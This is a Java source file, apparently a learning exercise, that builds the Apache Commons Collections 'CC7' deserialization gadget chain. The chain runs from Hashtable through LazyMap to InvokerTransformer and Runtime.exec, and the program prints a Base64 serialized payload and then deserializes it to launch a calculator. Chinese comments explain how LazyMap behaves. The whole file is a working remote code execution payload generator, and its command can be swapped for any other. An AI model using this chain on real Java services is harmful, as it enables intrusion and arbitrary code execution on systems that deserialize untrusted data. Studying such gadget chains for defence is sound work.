package CC7;

import org.apache.commons.codec.binary.Base64;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.AbstractMapDecorator;
import org.apache.commons.collections.map.LazyMap;
import utils.Deserializer;
import utils.Serializer;

import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Hashtable;
import java.util.Map;
/*
    Payload method chain:

    java.util.Hashtable.readObject
    java.util.Hashtable.reconstitutionPut
    org.apache.commons.collections.map.AbstractMapDecorator.equals
    java.util.AbstractMap.equals
    org.apache.commons.collections.map.LazyMap.get
    org.apache.commons.collections.functors.ChainedTransformer.transform
    org.apache.commons.collections.functors.InvokerTransformer.transform
    java.lang.reflect.Method.invoke
    sun.reflect.DelegatingMethodAccessorImpl.invoke
    sun.reflect.NativeMethodAccessorImpl.invoke
    sun.reflect.NativeMethodAccessorImpl.invoke0
    java.lang.Runtime.exec
*/
public class CC7 {
    public static void main(String[] args) throws Exception {
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", null}),
                new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, null}),
//                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"open -a Calculator"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(new Transformer[]{});

        // 通过decorate()方法获取到LazyMap对象，并将ChainedTransformer传入
        LazyMap lazyMap1 = (LazyMap) LazyMap.decorate(new HashMap(), chainedTransformer);
        LazyMap lazyMap2 = (LazyMap) LazyMap.decorate(new HashMap(), chainedTransformer);

        lazyMap1.put("yy", 1);
        lazyMap2.put("zZ", 1);


        Hashtable hashtable = new Hashtable();
        hashtable.put(lazyMap1, "hello");
        hashtable.put(lazyMap2, "world");

        Field iTransformers = chainedTransformer.getClass().getDeclaredField("iTransformers");
        iTransformers.setAccessible(true);
        iTransformers.set(chainedTransformer, transformers);

        //LazyMap的特性
        // 惰性加载/延迟计算
        //当从 Map 中获取一个不存在的键时，LazyMap 不会立即返回 null，而是：
        //使用预定义的 Transformer 动态生成一个值
        //将该键值对自动添加到 Map 中
        //返回生成的值
        lazyMap2.remove("yy");

        byte[] serialize = Serializer.serialize(hashtable);
        String base64Encoded = Base64.encodeBase64String(serialize);
        System.out.println("Base64 Payload:\n" + base64Encoded);
        Object deserialize = Deserializer.deserialize(serialize);
        System.out.println(deserialize);
    }
}
